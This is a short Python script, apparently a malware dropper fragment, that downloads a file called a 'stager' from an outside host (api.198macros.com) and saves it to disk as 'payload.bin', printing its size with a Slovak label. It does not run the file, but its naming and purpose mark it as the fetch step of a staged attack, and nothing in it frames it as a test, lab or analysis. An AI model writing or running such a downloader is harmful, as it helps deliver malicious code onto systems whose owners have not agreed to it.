import requests

url = "https://api.198macros.com/download-stager"

response = requests.get(url, timeout=10)
response.raise_for_status()

with open("payload.bin", "wb") as f:
    f.write(response.content)

print("downloaded")
print(f"Veľkosť: {len(response.content)} bajtov")
